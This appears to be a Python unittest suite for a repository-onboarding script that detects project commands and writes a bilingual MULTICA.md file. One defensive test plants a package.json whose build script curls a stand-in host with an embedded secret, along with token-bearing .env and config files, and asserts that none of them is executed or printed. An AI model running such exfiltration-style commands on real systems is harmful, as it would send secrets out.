import contextlib
import importlib.util
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock


ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / 'scripts/multica-sync'))
SPEC = importlib.util.spec_from_file_location('project_setup', ROOT / 'scripts/multica-sync/project_setup.py')
setup = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(setup)
SECRET = 'DO_NOT_LEAK_PROJECT_SETUP_SECRET'


class ProjectSetupFixture(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix='multica-project-')
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / '产品 repo with spaces'
        self.root.mkdir()

    def write(self, relative, text):
        path = self.root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding='utf-8')
        return path

    def call(self, *args):
        stdout, stderr = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(stdout), contextlib.redirect_stderr(stderr):
            code = setup.main(['--repo', str(self.root), '--output', 'json', *args])
        return code, stdout.getvalue(), stderr.getvalue()

    def report(self, *args, code=0):
        actual, out, err = self.call(*args)
        self.assertEqual(actual, code, err)
        self.assertEqual(err, '')
        return json.loads(out)

    def node(self, **overrides):
        package = {'scripts': {'test': 'vitest run', 'build': 'vite build', 'lint': 'eslint .', 'e2e': 'playwright test'}}
        package.update(overrides)
        self.write('package.json', json.dumps(package))
        self.write('pnpm-lock.yaml', 'lockfileVersion: 9')

    def complete_args(self):
        return ['--layout', 'backend', '--ui-test-path', 'N/A: separate frontend repo',
                '--api-test-path', 'N/A: no API tests yet', '--unit-test-command', 'python -m unittest',
                '--install-command', 'N/A: stdlib only', '--lint-command', 'N/A: no linter',
                '--build-command', 'N/A: interpreted source', '--e2e-command', 'N/A: separate frontend repo']


class ProjectSetupTests(ProjectSetupFixture):
    def test_default_preview_is_read_only_and_unknowns_remain_pending(self):
        report = self.report()
        self.assertEqual(list(self.root.iterdir()), [])
        self.assertEqual(report['context']['action'], 'planned')
        self.assertEqual(report['context']['fields']['layout']['value'], 'PENDING')
        self.assertEqual(report['context']['fields']['unit_test']['value'], 'PENDING')
        self.assertEqual(report['selected_platforms']['status'], 'NOT_SELECTED')
        self.assertFalse(report['overall']['execution_ready'])
        self.assertEqual(report['overall']['status'], 'BLOCKED')

    def test_run_creates_bilingual_template_and_repeat_preserves_bytes(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                target = self.root / 'MULTICA.md'
                target.unlink(missing_ok=True)
                self.node(workspaces=['packages/*'])
                (self.root / 'tests/e2e').mkdir(parents=True, exist_ok=True)
                (self.root / 'tests/api').mkdir(parents=True, exist_ok=True)
                report = self.report('--mode', 'run', '--language', language)
                self.assertEqual(report['context']['action'], 'created')
                content = target.read_bytes()
                self.assertIn(b'multica-*', content)
                self.assertIn(b'G0/G4', content)
                self.assertIn(b'in_review', content)
                self.assertNotIn(str(self.root).encode(), content)
                self.assertNotIn(b'<!--', content)
                self.assertIn(b'| **layout** | `monorepo` |', content)
                self.assertIn(b'unit_test: pnpm run test', content)
                self.assertEqual(self.report('--mode', 'run')['context']['action'], 'preserved')
                self.assertEqual(target.read_bytes(), content)
                self.report('--mode', 'check', code=2)
                self.assertEqual(target.read_bytes(), content)

    def test_existing_context_is_authoritative_and_never_echoed(self):
        content = ('# Human context\r\n' + SECRET + '\r\n').encode('utf-8')
        target = self.root / 'MULTICA.md'
        target.write_bytes(content)
        for mode, expected in (('dry-run', 0), ('run', 0), ('check', 2)):
            report = self.report('--mode', mode, '--layout', 'frontend', code=expected)
            self.assertEqual(report['context']['action'], 'preserved')
            self.assertTrue(report['context']['issues'])
            self.assertNotIn(SECRET, json.dumps(report))
            self.assertEqual(target.read_bytes(), content)

    def test_unfilled_original_template_is_blocked(self):
        shutil.copyfile(ROOT / 'templates/zh_CN/MULTICA.md', self.root / 'MULTICA.md')
        report = self.report('--mode', 'check', code=2)
        self.assertTrue(any('layout' in issue for issue in report['context']['issues']))
        self.assertTrue(any('template comments' in issue for issue in report['context']['optional_pending']))

    def test_check_missing_file_never_creates_it(self):
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['action'], 'missing')
        self.assertEqual(list(self.root.iterdir()), [])

    def test_node_sources_and_explicit_overrides(self):
        self.node(packageManager='yarn@4.0.0')
        self.write('package-lock.json', '{}')
        report = self.report('--layout', 'frontend', '--unit-test-command', 'custom-runner "quoted 测试"',
                             '--lint-command=--literal-leading-dash')
        fields = report['context']['fields']
        self.assertEqual(fields['install']['value'], 'yarn install')
        self.assertEqual(fields['build']['source'], 'package.json:scripts.build')
        self.assertEqual(fields['unit_test']['value'], 'custom-runner "quoted 测试"')
        self.assertEqual(fields['lint']['value'], '--literal-leading-dash')
        self.assertEqual(fields['layout']['value'], 'frontend')

    def test_lockfile_ambiguity_and_default_test_are_pending(self):
        self.node(scripts={'test': 'echo "Error: no test specified" && exit 1'})
        report = self.report()
        self.assertEqual(report['context']['fields']['unit_test']['status'], 'PENDING')
        self.write('yarn.lock', '')
        report = self.report()
        self.assertEqual(report['context']['fields']['install']['status'], 'PENDING')
        self.assertTrue(report['warnings'])

    def test_unit_script_is_preferred_and_supported_without_test(self):
        for scripts in ({'test:unit': 'vitest run'}, {'test': 'integration-runner', 'test:unit': 'vitest run'}):
            self.node(scripts=scripts)
            field = self.report()['context']['fields']['unit_test']
            self.assertEqual(field['value'], 'pnpm run test:unit')
            self.assertEqual(field['source'], 'package.json:scripts.test:unit')

    def test_all_supported_managers_and_unsupported_package_manager(self):
        self.node()
        for manager in ('npm', 'pnpm', 'yarn', 'bun'):
            with self.subTest(manager=manager):
                self.node(packageManager=manager + '@1.2.3')
                report = self.report()
                self.assertEqual(report['context']['fields']['unit_test']['value'], manager + ' run test')
        self.node(packageManager='unknown@1')
        report = self.report()
        self.assertEqual(report['context']['fields']['install']['status'], 'PENDING')

    def test_pytest_requires_explicit_configuration(self):
        (self.root / 'tests').mkdir()
        self.assertEqual(self.report()['context']['fields']['unit_test']['status'], 'PENDING')
        for filename, content in (('pytest.ini', '[pytest]\ntestpaths = tests'),
                                  ('setup.cfg', '[tool:pytest]\ntestpaths = tests'),
                                  ('tox.ini', '[pytest]\naddopts = -q'),
                                  ('pyproject.toml', '[tool.pytest.ini_options]\ntestpaths = ["tests"]')):
            with self.subTest(filename=filename):
                self.write(filename, content)
                report = self.report()
                field = report['context']['fields']['unit_test']
                if filename == 'pyproject.toml' and setup.tomllib is None:
                    self.assertEqual(field['status'], 'PENDING')
                    self.assertTrue(report['warnings'])
                else:
                    self.assertEqual(field['value'], 'python -m pytest')
                    self.assertIn(filename, field['source'])
                (self.root / filename).unlink()

    def test_toml_requires_real_valid_pytest_table(self):
        if setup.tomllib is None:
            self.skipTest('stdlib tomllib is unavailable; fallback is covered separately')
        for header in ('[tool.pytest.ini_options]', '["tool"."pytest"."ini_options"]'):
            self.write('pyproject.toml', header + '\ntestpaths = ["tests"]')
            self.assertEqual(self.report()['context']['fields']['unit_test']['value'], 'python -m pytest')
        self.write('pyproject.toml', 'description = """\n[tool.pytest.ini_options]\n"""\n')
        self.assertEqual(self.report()['context']['fields']['unit_test']['status'], 'PENDING')
        for malformed in ('[tool.pytest.ini_options]\n' + SECRET,
                          '[tool.pytest.ini_options]\ntestpaths = ['):
            self.write('pyproject.toml', malformed)
            code, out, err = self.call()
            self.assertEqual(code, 1)
            self.assertEqual(out, '')
            self.assertIn('not valid TOML', err)
            self.assertNotIn(SECRET, err)

    def test_toml_without_stdlib_parser_requires_explicit_override(self):
        self.write('pyproject.toml', '[tool.pytest.ini_options]\ntestpaths = ["tests"]')
        with mock.patch.object(setup, 'tomllib', None):
            report = self.report()
            self.assertEqual(report['context']['fields']['unit_test']['status'], 'PENDING')
            self.assertTrue(any('--unit-test-command' in warning for warning in report['warnings']))
            report = self.report('--unit-test-command', 'python -m pytest')
            self.assertEqual(report['context']['fields']['unit_test']['value'], 'python -m pytest')

    def test_absolute_command_flag_and_unc_paths_are_rejected_without_echo(self):
        for command in ('pytest --rootdir=/srv/private/' + SECRET,
                        'pytest --rootdir="/srv/private/' + SECRET + '"',
                        'pytest \\\\server\\share\\' + SECRET,
                        'pytest --rootdir=\\\\server\\share\\' + SECRET):
            for mode in ('dry-run', 'run', 'check'):
                code, out, err = self.call('--mode', mode, '--unit-test-command', command)
                self.assertEqual(code, 1)
                self.assertEqual(out, '')
                self.assertNotIn(SECRET, err)
                self.assertNotIn(command, err)
        self.assertFalse((self.root / 'MULTICA.md').exists())

    def test_explicit_paths_must_exist_or_have_na_reason(self):
        (self.root / '实际 ui').mkdir()
        report = self.report('--ui-test-path', '实际 ui', '--api-test-path', 'N/A（见独立后端仓）')
        self.assertEqual(report['context']['fields']['ui_test_path']['value'], '实际 ui/')
        self.assertEqual(report['context']['fields']['api_test_path']['value'], 'N/A（见独立后端仓）')
        for args in (['--ui-test-path', 'missing'], ['--api-test-path', 'N/A'],
                     ['--ui-test-path', '../escape'], ['--unit-test-command', 'N/A: skipped'],
                     ['--layout', 'guess'], ['--unit-test-command', ''],
                     ['--unit-test-command', 'first\nsecond']):
            with self.subTest(args=args):
                code, out, err = self.call(*args)
                self.assertEqual(code, 1)
                self.assertEqual(out, '')
                self.assertTrue(err.startswith('project-setup:'))

    def test_malicious_scripts_env_and_local_config_are_never_executed_or_printed(self):
        self.node(scripts={'test': 'echo ' + SECRET + ' && touch executed',
                           'build': 'curl https://invalid.example/' + SECRET})
        self.write('.env', 'TOKEN=' + SECRET)
        self.write('config.local.json', '{"token":"' + SECRET + '"}')
        with mock.patch('subprocess.run', side_effect=AssertionError('No commands allowed')), \
                mock.patch('socket.socket', side_effect=AssertionError('No network allowed')):
            for mode, expected in (('dry-run', 0), ('run', 0), ('check', 2)):
                code, out, err = self.call('--mode', mode)
                self.assertEqual(code, expected, err)
                self.assertNotIn(SECRET, out + err)
        self.assertFalse((self.root / 'executed').exists())
        self.assertNotIn(SECRET, (self.root / 'MULTICA.md').read_text(encoding='utf-8'))

    def test_selected_platforms_only_report_names_presence_and_unverified(self):
        # Avoid clearing/repopulating the native Windows environment: restoring
        # empty Git config values through putenv can remove them for children.
        with mock.patch.object(setup.os, 'environ', dict(os.environ, JIRA_PASSWORD=SECRET)):
            report = self.report('--platform', 'jira', '--platform', 'jira', '--platform', 'confluence',
                                 '--platform', 'jenkins', '--platform', 'apifox', '--platform', 'figma',
                                 '--platform', 'knowledge-base')
        selected = report['selected_platforms']['selected']
        self.assertEqual(len(selected), 6)
        for platform in selected:
            self.assertEqual(platform['connectivity'], 'UNVERIFIED')
            self.assertTrue(platform['adapter_files'])
            self.assertTrue(platform['environment'])
            self.assertFalse(any('value' in item for item in platform['environment']))
        self.assertIn({'name': 'JIRA_PASSWORD', 'present': True}, selected[0]['environment'])
        self.assertNotIn(SECRET, json.dumps(report))

    def test_malformed_inputs_and_nonexistent_repo_have_safe_errors(self):
        for filename, contents in (('package.json', '{' + SECRET), ('package.json', '[]'),
                                   ('package.json', '{"scripts": []}'),
                                   ('package.json', '{"scripts": {"test": 3}}'),
                                   ('pytest.ini', SECRET)):
            with self.subTest(filename=filename, contents=contents):
                path = self.write(filename, contents)
                code, out, err = self.call()
                self.assertEqual(code, 1)
                self.assertEqual(out, '')
                self.assertNotIn(SECRET, err)
                path.unlink()
        original = self.root
        self.root = self.root / 'missing'
        self.assertEqual(self.call()[0], 1)
        self.root = original
        self.assertEqual(self.call('--unknown', SECRET)[0], 1)
        self.assertNotIn(SECRET, self.call('--unknown', SECRET)[2])

    def test_symbolic_links_and_traversal_are_rejected_without_reading(self):
        outside = Path(self.tmp.name) / 'outside.json'
        outside.write_text('{' + SECRET, encoding='utf-8')
        for name in ('package.json', 'MULTICA.md'):
            link = self.root / name
            try:
                link.symlink_to(outside)
            except OSError:
                self.skipTest('Symbolic link creation is not available')
            try:
                code, out, err = self.call('--mode', 'run')
                self.assertEqual(code, 1)
                self.assertNotIn(SECRET, out + err)
                self.assertEqual(outside.read_text(), '{' + SECRET)
            finally:
                link.unlink()
        self.assertEqual(self.call('--ui-test-path', str(outside.parent))[0], 1)
        self.assertEqual(self.call('--ui-test-path', 'tests:stream')[0], 1)

    def test_exclusive_creation_preserves_concurrent_winner(self):
        real_open = setup.os.open
        winner = b'# Concurrent owner\r\nDO_NOT_LEAK_PROJECT_SETUP_SECRET\r\n'
        def concurrent(path, flags, mode):
            Path(path).write_bytes(winner)
            return real_open(path, flags, mode)
        with mock.patch.object(setup.os, 'open', side_effect=concurrent):
            report = self.report('--mode', 'run')
        self.assertEqual(report['context']['action'], 'preserved_concurrent')
        self.assertEqual((self.root / 'MULTICA.md').read_bytes(), winner)
        self.assertNotIn(SECRET, json.dumps(report))

    def test_existing_context_paths_are_checked_and_na_needs_reason(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        content = path.read_text(encoding='utf-8')
        self.assertFalse(any(issue.startswith(('layout:', 'unit_test:', 'ui_test_path:', 'api_test_path:'))
                             for issue in self.report('--mode', 'check', code=2)['context']['issues']))
        path.write_text(content.replace('N/A: separate frontend repo', 'missing/ui'), encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertTrue(any('directory does not exist' in issue for issue in report['context']['issues']))

    def test_completed_context_can_be_static_ok_but_never_execution_ready(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        content = path.read_text(encoding='utf-8')
        self.assertNotIn('N/A: no API tests yet<ISSUE', content)
        self.assertTrue(any('table field' in issue for issue in self.report('--mode', 'check', code=2)['context']['optional_pending']))
        # Finish the identity, optional platform and credential-name table cells.
        content = '\n'.join(line.replace('PENDING', 'N/A: no deployment or platform integration')
                            if line.startswith('|') else line for line in content.splitlines()) + '\n'
        path.write_text(content, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['status'], 'STATIC_OK', report['context']['issues'])
        self.assertEqual(report['overall']['status'], 'BLOCKED')
        self.assertFalse(report['runtime_verification']['execution_ready'])

    def test_optional_platform_and_draft_fields_do_not_block_local_context(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        content = path.read_text(encoding='utf-8').replace(
            '| **服务名**（CI `--service`） | PENDING |',
            '| **服务名**（CI `--service`） | N/A: library without deployment |')
        path.write_text(content, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['status'], 'STATIC_OK', report['context']['issues'])
        self.assertTrue(report['context']['optional_pending'])
        self.assertEqual(report['selected_platforms']['status'], 'NOT_SELECTED')
        self.assertFalse(report['overall']['execution_ready'])

    def test_required_branch_values_blank_unit_and_service_na_are_blocked(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        complete = path.read_text(encoding='utf-8').replace(
            '| **服务名**（CI `--service`） | PENDING |',
            '| **服务名**（CI `--service`） | N/A: library without deployment |')
        self.assertEqual(setup.inspect_context(self.root, complete)['status'], 'STATIC_OK')
        for branch in ('deploy branch', 'feature branch'):
            for value in ('', '   ', 'PENDING', '`TODO`', 'TBD', '<branch>', '<!-- fill -->'):
                with self.subTest(branch=branch, value=value):
                    altered = setup.re.sub(r'^\| ' + branch + r' \|[^\n]*',
                                           '| ' + branch + ' | ' + value + ' |', complete, flags=setup.re.M)
                    path.write_text(altered, encoding='utf-8')
                    report = self.report('--mode', 'check', code=2)
                    self.assertEqual(report['context']['status'], 'BLOCKED')
                    self.assertTrue(any(issue.startswith('branches:') for issue in report['context']['issues']))
        altered = complete.replace('unit_test: python -m unittest', 'unit_test:   ').replace(
            'build: N/A: interpreted source', 'build: npm run build')
        path.write_text(altered, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertTrue(any(issue.startswith('unit_test:') for issue in report['context']['issues']))
        altered = complete.replace('N/A: library without deployment', '`N/A`')
        path.write_text(altered, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['status'], 'BLOCKED')
        self.assertTrue(any(issue.startswith('service:') for issue in report['context']['issues']))
        self.assertFalse(report['overall']['execution_ready'])

    def test_text_report_and_encoding_and_large_file_errors(self):
        code, out, err = self.call('--output', 'text', '--platform', 'figma')
        self.assertEqual(code, 0, err)
        self.assertIn('Selected platforms', out)
        self.assertIn('Runtime verification', out)
        self.assertIn('execution_ready=false', out)
        (self.root / 'package.json').write_bytes(b'\xff')
        self.assertEqual(self.call()[0], 1)
        (self.root / 'package.json').write_bytes(b' ' * (setup.MAX_BYTES + 1))
        self.assertEqual(self.call()[0], 1)


class ContextCompletionTests(ProjectSetupFixture):
    def answer(self, plan, answers):
        output = io.StringIO()
        with mock.patch('builtins.input', side_effect=answers) as inputs, contextlib.redirect_stdout(output):
            setup.collect_completion(plan, True)
        return inputs, output.getvalue()

    def known(self):
        self.node(workspaces=['packages/*'])
        for relative in ('tests/e2e', 'tests/api'):
            (self.root / relative).mkdir(parents=True, exist_ok=True)

    def finish(self, language='zh_CN'):
        self.known()
        plan = setup.plan_completion(self.root, language)
        self.answer(plan, ['catalog-service', 'n'])
        setup.write_completion(plan)
        return plan

    def test_service_blank_and_bare_na_retry_with_guidance_before_input(self):
        self.known()
        plan = setup.plan_completion(self.root)
        output = io.StringIO()
        answers = iter(['', 'N/A', 'https://invalid/' + SECRET,
                        'N/A: 本项目不单独部署', ''])
        def respond(prompt):
            guidance = output.getvalue()
            if ' service' in prompt:
                self.assertIn('CI/部署服务标识 / CI/deployment service identifier', guidance)
                self.assertIn('user-service', guidance)
                self.assertIn('N/A: 本项目不单独部署', guidance)
                self.assertIn('N/A: this project has no deployment', guidance)
                self.assertIn('no default; Enter is invalid', guidance)
                self.assertIn('bare N/A is invalid', guidance)
                self.assertNotIn('Repo #1 service', guidance)
            return next(answers)
        with mock.patch('builtins.input', side_effect=respond) as inputs, contextlib.redirect_stdout(output):
            setup.collect_completion(plan, True)
        self.assertEqual(inputs.call_count, 5)
        self.assertEqual(plan['values']['service'], 'N/A: 本项目不单独部署')
        self.assertEqual(plan['missing'], [])
        self.assertNotIn(SECRET, output.getvalue())
        self.assertEqual(output.getvalue().count('无效 / Invalid:'), 3)
        self.assertFalse((self.root / 'MULTICA.md').exists())

    def test_all_required_and_selected_optional_fields_are_explained_before_input(self):
        for path in ('tests/e2e', 'tests/api'):
            (self.root / path).mkdir(parents=True)
        plan = dict(root=self.root, missing=list(setup.CONTEXT_FIELDS), values={})
        output = io.StringIO()
        expected = list(setup.REQUIRED_CONTEXT) + ['optional'] + list(setup.OPTIONAL_CONTEXT)
        def respond(prompt):
            key = expected.pop(0)
            guidance = output.getvalue()
            if key == 'optional':
                self.assertIn('Default n; Enter records not configured', guidance)
                self.assertNotIn('optional context', guidance)
                for name in setup.OPTIONAL_CONTEXT:
                    self.assertIn(setup.CONTEXT_HELP[name][0], guidance)
                return 'y'
            self.assertTrue(prompt.startswith('Repo #1 ' + key))
            self.assertIn(setup.context_guidance(key), guidance)
            self.assertNotIn('Repo #1 ' + key, guidance)
            self.assertIn('no default; Enter is invalid', setup.context_guidance(key))
            return setup.CONTEXT_HELP[key][2][0]
        with mock.patch('builtins.input', side_effect=respond), contextlib.redirect_stdout(output):
            setup.collect_completion(plan, True)
        self.assertEqual(expected, [])
        self.assertEqual(plan['missing'], [])
        self.assertEqual(len(plan['values']), 16)
        self.assertFalse((self.root / 'MULTICA.md').exists())
        self.assertFalse((self.root / 'docs/test/APP-123').exists())

    def test_public_examples_pass_validation_and_help_reference_covers_every_field(self):
        for path in ('tests/e2e', 'tests/api'):
            (self.root / path).mkdir(parents=True)
        self.assertEqual(set(setup.CONTEXT_HELP), set(setup.CONTEXT_FIELDS))
        reference = setup.context_help_reference()
        for key in setup.CONTEXT_FIELDS:
            self.assertIn(setup.context_guidance(key), reference)
            for example in setup.CONTEXT_HELP[key][2]:
                with self.subTest(key=key, example=example):
                    self.assertTrue(setup.validate_context_value(self.root, key, example))
        for key in ('layout', 'unit_test', 'deploy_branch', 'feature_branch'):
            self.assertIn('N/A is invalid', setup.context_guidance(key))
        for layout in setup.LAYOUTS:
            self.assertIn(layout + '=', setup.context_guidance('layout'))

    def test_known_node_bilingual_complete_first_run_and_zero_question_repeat(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                (self.root / 'MULTICA.md').unlink(missing_ok=True)
                self.finish(language)
                target = self.root / 'MULTICA.md'
                content = target.read_bytes()
                self.assertEqual(setup.inspect_context(self.root, content.decode())['status'], 'STATIC_OK')
                self.assertIn(b'N/A: not configured during onboarding', content)
                self.assertNotIn(b'| PENDING |', content)
                plan = setup.plan_completion(self.root, language)
                self.assertEqual(plan['missing'], [])
                with mock.patch('builtins.input') as inputs:
                    setup.collect_completion(plan, True)
                inputs.assert_not_called()
                self.assertFalse(setup.write_completion(plan))
                self.assertEqual(target.read_bytes(), content)

    def test_unknown_project_retries_without_echo_or_writes_and_optional_configure(self):
        plan = setup.plan_completion(self.root)
        self.assertFalse((self.root / 'MULTICA.md').exists())
        answers = ['not-a-layout', 'backend', 'https://invalid/' + SECRET, 'N/A: no deployment',
                   '../outside', 'N/A: no UI', 'N/A: no API', 'N/A: no tests', 'python -m unittest',
                   'maybe', 'y', 'N/A: single repo', 'docs/cases/', 'N/A: no platform',
                   'N/A: stdlib only', 'N/A: no linter', 'N/A: interpreted source', 'N/A: no UI',
                   'password=' + SECRET, 'APP_UI_USERNAME / APP_UI_PASSWORD', 'API_TEST_TOKEN']
        inputs, output = self.answer(plan, answers)
        self.assertEqual(inputs.call_count, len(answers))
        self.assertNotIn(SECRET, output)
        self.assertFalse((self.root / 'MULTICA.md').exists())
        setup.write_completion(plan)
        self.assertEqual(setup.plan_completion(self.root)['missing'], [])
        self.assertFalse((self.root / 'docs/cases').exists())

    def test_python_detection_keeps_unit_command_and_collects_business_facts(self):
        self.write('pytest.ini', '[pytest]\ntestpaths = tests\n')
        plan = setup.plan_completion(self.root, 'en_US')
        inputs, _ = self.answer(plan, ['backend', 'N/A: library', 'N/A: no UI', 'N/A: no API', 'n'])
        self.assertEqual(inputs.call_count, 5)
        self.assertEqual(plan['values']['unit_test'], 'python -m pytest')
        setup.write_completion(plan)
        self.assertEqual(setup.plan_completion(self.root)['missing'], [])

    def test_original_bilingual_templates_collect_unknown_facts_and_enter_skips_optional(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                target=self.root/'MULTICA.md'
                shutil.copyfile(ROOT/'templates'/language/'MULTICA.md',target)
                plan=setup.plan_completion(self.root,language)
                self.assertEqual(plan['values']['deploy_branch'],'dev')
                self.assertIn('local_draft_path',plan['missing'])
                self.assertIn('layout',plan['missing'])
                self.answer(plan,['backend','N/A: library','N/A: no UI','N/A: no API','python -m unittest',''])
                setup.write_completion(plan)
                self.assertEqual(setup.plan_completion(self.root,language)['missing'],[])
                self.assertNotIn(b'<!--',target.read_bytes())

    def test_old_partial_draft_preserves_bom_newlines_valid_spans_and_notes(self):
        self.known()
        fields, _ = setup.detect(self.root, setup.argparse.Namespace())
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                text = setup.generate(language, fields).replace('unit_test: pnpm run test', 'unit_test: PENDING')
                text += '\n# Owner notes\n' + SECRET + '\nKeep this exact spacing.  \n'
                original = b'\xef\xbb\xbf' + text.replace('\n', '\r\n').encode()
                target = self.root / 'MULTICA.md'
                target.write_bytes(original)
                plan = setup.plan_completion(self.root, language)
                self.answer(plan, ['catalog-service', 'n'])
                self.assertNotIn('unit_test', plan['missing'])
                result = setup.render_completion(plan)
                self.assertTrue(result.startswith(b'\xef\xbb\xbf'))
                self.assertNotIn(b'\n', result.replace(b'\r\n', b''))
                for line in original.decode('utf-8-sig').splitlines(keepends=True):
                    if 'PENDING' not in line:
                        self.assertIn(line.encode(), result)
                setup.write_completion(plan)
                self.assertTrue(target.read_bytes().endswith(('# Owner notes\r\n' + SECRET + '\r\nKeep this exact spacing.  \r\n').encode()))
                self.assertEqual(setup.plan_completion(self.root, language)['missing'], [])

    def test_missing_representations_append_without_touching_existing_content(self):
        self.finish('en_US')
        target = self.root / 'MULTICA.md'
        original = target.read_text(encoding='utf-8')
        original = setup.re.sub(r'^unit_test:[^\n]*\n', '', original, flags=setup.re.M)
        target.write_bytes(original.encode())
        plan = setup.plan_completion(self.root, 'en_US')
        self.assertEqual(plan['missing'], [])
        result = setup.render_completion(plan)
        self.assertTrue(result.startswith(original.encode()))
        self.assertIn(b'unit_test: pnpm run test', result)
        setup.write_completion(plan)
        self.assertEqual(setup.plan_completion(self.root)['missing'], [])

    def test_secondary_existing_api_path_precedes_detected_path_and_explicit_conflicts_stop(self):
        (self.root/'custom/api').mkdir(parents=True)
        for language, label in (('zh_CN','manifest 路径'),('en_US','Manifest path')):
            with self.subTest(language=language):
                target=self.root/'MULTICA.md'
                target.unlink(missing_ok=True)
                self.finish(language)
                text=target.read_text(encoding='utf-8').replace('| **API manifest** | tests/api/ |',
                                                              '| **API manifest** | PENDING |')
                text=setup.re.sub(r'^\| '+label+r' \|[^\r\n]*',
                                  '| '+label+' | `custom/api/` |',text,flags=setup.re.M)
                target.write_bytes(text.encode())
                plan=setup.plan_completion(self.root,language)
                self.assertNotIn('api_test_path',plan['missing'])
                self.assertEqual(plan['values']['api_test_path'],'custom/api/')
                with mock.patch('builtins.input') as inputs:
                    setup.collect_completion(plan,True)
                inputs.assert_not_called()
                setup.write_completion(plan)
                completed=target.read_bytes()
                self.assertIn(b'| **API manifest** | custom/api/ |',completed)
                self.assertIn(('| '+label+' | `custom/api/` |').encode(),completed)
                self.assertEqual(setup.plan_completion(self.root,language)['missing'],[])
                conflict=completed.replace(b'| **API manifest** | custom/api/ |',
                                           b'| **API manifest** | tests/api/ |')
                target.write_bytes(conflict)
                with self.assertRaises(setup.SetupError):
                    setup.plan_completion(self.root,language)
                self.assertEqual(target.read_bytes(),conflict)

    def test_bilingual_annotated_values_agree_between_completion_and_inspection_without_echo(self):
        for language in ('zh_CN','en_US'):
            with self.subTest(language=language):
                target=self.root/'MULTICA.md'
                target.unlink(missing_ok=True)
                self.finish(language)
                text=target.read_text(encoding='utf-8')
                note=' (server only; '+SECRET+')'
                text=text.replace('| **layout** | `monorepo` |','| **layout** | `backend`'+note+' |')
                text=text.replace('| tests/e2e/ |','| `tests/e2e/`'+note+' |')
                text=text.replace('| tests/api/ |','| `tests/api/`'+note+' |')
                text=text.replace('| catalog-service |','| `N/A: library without deployment`'+note+' |')
                text=text.replace('| pnpm run test |','| `pnpm run test`'+note+' |')
                target.write_bytes(text.encode())
                plan=setup.plan_completion(self.root,language)
                self.assertEqual(plan['missing'],[])
                self.assertEqual(plan['values']['layout'],'backend')
                report=self.report('--mode','check',code=2)
                self.assertEqual(report['context']['status'],'STATIC_OK',report['context']['issues'])
                self.assertNotIn(SECRET,json.dumps(report))
                with mock.patch('builtins.input') as inputs:
                    setup.collect_completion(plan,True)
                inputs.assert_not_called()
                self.assertFalse(setup.write_completion(plan))
                self.assertEqual(target.read_bytes(),text.encode())

    def test_bilingual_two_layout_choices_need_explicit_selection_and_preserve_other_bytes(self):
        alternatives=('`frontend` \\| `backend`',
                      '`frontend` (UI only) \\| `backend` (API only)',
                      '`frontend`（前端）\\| `backend`（后端）')
        for language,choices in ((language,choices) for language in ('zh_CN','en_US') for choices in alternatives):
            with self.subTest(language=language,choices=choices):
                target=self.root/'MULTICA.md'
                target.unlink(missing_ok=True)
                self.finish(language)
                text=target.read_text(encoding='utf-8').replace(
                    '| **layout** | `monorepo` |','| **layout** | '+choices+' |')
                text+='\n# Owner notes\n'+SECRET+'\nKeep this exact spacing.  \n'
                original=b'\xef\xbb\xbf'+text.replace('\n','\r\n').encode()
                target.write_bytes(original)
                plan=setup.plan_completion(self.root,language)
                # Even detected monorepo config must not silently choose between
                # two explicitly unselected layout alternatives.
                self.assertEqual(plan['missing'],['layout'])
                self.assertNotIn('layout',plan['values'])
                report=self.report('--mode','check',code=2)
                self.assertEqual(report['context']['status'],'BLOCKED')
                self.assertTrue(any(issue.startswith('layout:') for issue in report['context']['issues']))
                self.assertNotIn(SECRET,json.dumps(report))
                inputs,_=self.answer(plan,['backend'])
                self.assertEqual(inputs.call_count,1)
                setup.write_completion(plan)
                self.assertEqual(target.read_bytes(),original.replace(choices.encode(),b'backend'))
                self.assertEqual(self.report('--mode','check',code=2)['context']['status'],'STATIC_OK')
                repeat=setup.plan_completion(self.root,language)
                with mock.patch('builtins.input') as inputs:
                    setup.collect_completion(repeat,True)
                inputs.assert_not_called()
                self.assertFalse(setup.write_completion(repeat))

    def test_bilingual_selected_layout_with_other_layout_in_note_is_preserved_without_questions(self):
        for language,note in (('zh_CN','（API 位于 `backend` 仓库）'),
                              ('en_US',' (API lives in the `backend` repo)')):
            with self.subTest(language=language):
                target=self.root/'MULTICA.md'
                target.unlink(missing_ok=True)
                self.finish(language)
                text=target.read_text(encoding='utf-8').replace(
                    '| **layout** | `monorepo` |','| **layout** | `frontend`'+note+' |')
                text+='\n# Owner notes\n'+SECRET+'\nKeep this exact spacing.  \n'
                original=b'\xef\xbb\xbf'+text.replace('\n','\r\n').encode()
                target.write_bytes(original)
                for _ in range(2):
                    plan=setup.plan_completion(self.root,language)
                    self.assertEqual(plan['missing'],[])
                    self.assertEqual(plan['values']['layout'],'frontend')
                    report=self.report('--mode','check',code=2)
                    self.assertEqual(report['context']['status'],'STATIC_OK',report['context']['issues'])
                    self.assertNotIn(SECRET,json.dumps(report))
                    with mock.patch('builtins.input') as inputs:
                        setup.collect_completion(plan,True)
                    inputs.assert_not_called()
                    self.assertFalse(setup.write_completion(plan))
